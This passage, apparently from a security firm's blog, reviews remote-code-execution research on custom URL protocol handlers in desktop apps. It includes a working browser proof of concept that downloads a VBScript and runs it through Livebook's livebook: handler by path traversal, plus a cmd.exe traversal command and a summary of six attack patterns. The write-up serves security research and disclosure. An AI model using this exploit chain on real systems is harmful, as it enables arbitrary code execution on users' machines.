不過根據 [Cmd Hijack - a command/argument confusion with path traversal in cmd.exe](https://hackingiscool.pl/cmdhijack-command-argument-confusion-with-path-traversal-in-cmd-exe/) 所寫的，我們知道 `cmd /c "..."` 其實會先把 `...` 的部分當成 path 找找看存不存在可執行檔，如果存在就執行，不存在才去用其他方式處理。所以這就是為什麼 `cmd /c "ping 1.1.1.1/../../../../Windows/System32/calc.exe"` 會彈出計算機的原因了。

而這邊所遇到的情況和它很類似，但有點小小的不同，就是它出現的地方在 `cmd` 的 `start` 指令中。不過經過測試可以發現它和 `cmd /c` 一樣有優先尋找檔案是否存在的特性，所以可以得出結論:

-   `cmd /c start "livebook:/../../../../Windows/System32/calc.exe"` 會開啟 calc.exe
-   `cmd /c start "livebook:/../../../../Windows/System32/not_exist.exe"` 會尋找 protocol handler 開啟

這也就代表目前是有機會執行任何存在當前 file system 上的執行檔的，不過目標還是希望盡可能達成任意可控的 RCE。然而這個透過 path traversal 的部分是沒辦法弄成 UNC Path 的，所以沒辦法連接遠端 Samba Server。

這邊透過 Process Monitor 可以發現 Livebook 在啟動 cmd 時的 CWD 就在 User Home，所以結合 Chrome 的自動下載和利用 relative path traverse 到 `Downloads` 資料夾就能任意執行下載下來的檔案了:

```html
<a href="javascript:exp()">Open livebook</a>
<script>
    exp = () => {
        const file = new Blob(
            [
                `Set shell=CreateObject("wscript.shell")
Shell.Run("calc.exe")`
            ],
            { type: 'text/vbscript' }
        )
        const url = URL.createObjectURL(file)

        const name = Math.random().toString(36).slice(2) + '.vbs'
        const a = document.createElement('a')
        a.href = url
        a.download = name
        document.body.appendChild(a)
        a.click()
        location = 'livebook:peko/../Downloads/' + name
    }
</script>
```

### 攻擊模式整理

本節依 maple 筆記開頭的架構，將上述案例歸納為六種常見的攻擊模式：

1.  **Windows 風格的參數注入**：現代瀏覽器在呼叫外部程式前會先對 URL 進行編碼，使 Unix 風格的 `--flag` 難以注入（詳見〈 [先前的研究，與瀏覽器後來的改進](#先前的研究與瀏覽器後來的改進) 〉一節）。然而 Windows 程式普遍採用 `/xxx` 作為參數格式，若程式在解析 URL 時進行了額外處理， `/xxx` 仍可能被解析為獨立參數。例如 `odopen:/shutdown` 會被轉為 `OneDrive.exe /url:"odopen:/shutdown"` ，導致 `/shutdown` 被視為獨立參數而關閉 OneDrive 同步； [Paint.NET](#paintnet) 則是先移除 `paintdotnet:` 前綴並解碼後再交由參數處理流程，進而讓攻擊者得以注入 `/setenv` 。
2.  **Handler 實作缺陷**：程式在解析或傳遞 URL 時未做好驗證與邊界處理，直接將外部輸入送進危險的執行流程。例如 [Cider](#cider) 將 URL 直接拼接至 `executeJavaScript` 造成 code injection； [Livebook](#livebook) 則因 pattern matching 漏判沒有 `//` 的 `livebook:`，將 URL 交給 `cmd /c start` 觸發路徑穿越與任意程式執行。實務上這類實作缺陷也可能衍生 deserialization、prototype pollution 等問題。
3.  **在 Electron 中載入攻擊者可控的內容**：當 handler 允許新增筆記、開啟檔案或載入頁面時，一旦內容存在 XSS 漏洞，在啟用 `nodeIntegration` 的環境下即可直接達成 RCE；即便未啟用，仍可進一步尋找 `preload` 或 IPC 暴露的危險介面作為突破口。代表案例包含 [Joplin](#joplin) 、 [Xmind](#xmind) 、 [Obsidian](#obsidian) ，以及透過 iframe 載入 `file://` 頁面藉以存取 IPC 的 [Logseq](#logseq) 。
4.  **將 Handler 直接對應至內部指令**：部分應用程式未對可呼叫的範圍設下白名單，直接將 URL 對應到內部的指令分派機制，使外部網頁能觸發原本未打算對外開放的功能。例如 [Joplin](#joplin) 除了文件列出的操作外，還意外暴露了可寫入內容的 `newNote` ； [OneMore](#onemore) 更是直接透過 reflection 呼叫各類內部 command，連 `RunPluginCommand` 也能從外部觸發。
5.  **濫用高風險的內建功能**：安裝 plugin、修改環境變數等功能本身即具備執行程式碼的能力，若未設下適當的信任邊界或使用者確認機制，透過 protocol handler 暴露後便會直接形成 RCE。例如 [Leapp](#leapp) 直接從 npm 安裝 plugin、 [OneMore](#onemore) 載入並執行外部 plugin，以及 [Paint.NET](#paintnet) 的 `/setenv` 。
6.  **以 Handler 作為跳板觸發既有漏洞**：handler 本身未必存在缺陷，但扮演了跨越瀏覽器與本機軟體信任邊界的橋樑，使外部網頁能觸及應用程式內部的其他漏洞。例如 [Obsidian](#obsidian) 先透過 `new` 插入 iframe，再進一步利用 `app://local/` 達成任意讀檔。

實務上，這些攻擊模式往往會彼此串聯：例如 [Paint.NET](#paintnet) 結合了參數注入與高風險功能， [Cider](#cider) 則是將 code injection 與 IPC 安裝 plugin 串成完整的 RCE 攻擊鏈。

## 結語

回顧這份研究筆記，maple 所運用的底層技術皆屬經典手法：XSS、指令注入、DLL 載入、UNC path 等。這項研究之所以能在短時間內產出 10+ 個 RCE，關鍵在於一開始便選對了具潛力且較少人關注的攻擊面。進入 AI 時代後，這項能力只會更加關鍵。AI 能大幅加速程式碼分析與驗證的過程，但「決定研究方向、鎖定值得深入的攻擊面」仍仰賴研究者的洞察力，而上述整理的攻擊模式，正是這套思維的具體呈現。

若你心中也有想深入探索的攻擊面，歡迎報名 [DEVCORE 2027 第十一屆實習生計畫](https://devco.re/blog/2026/12/15/11th-internship-program-recruit/) （報名截止時間為 2027/01/10 23:59），期待下一份具代表性的研究成果出自你手。
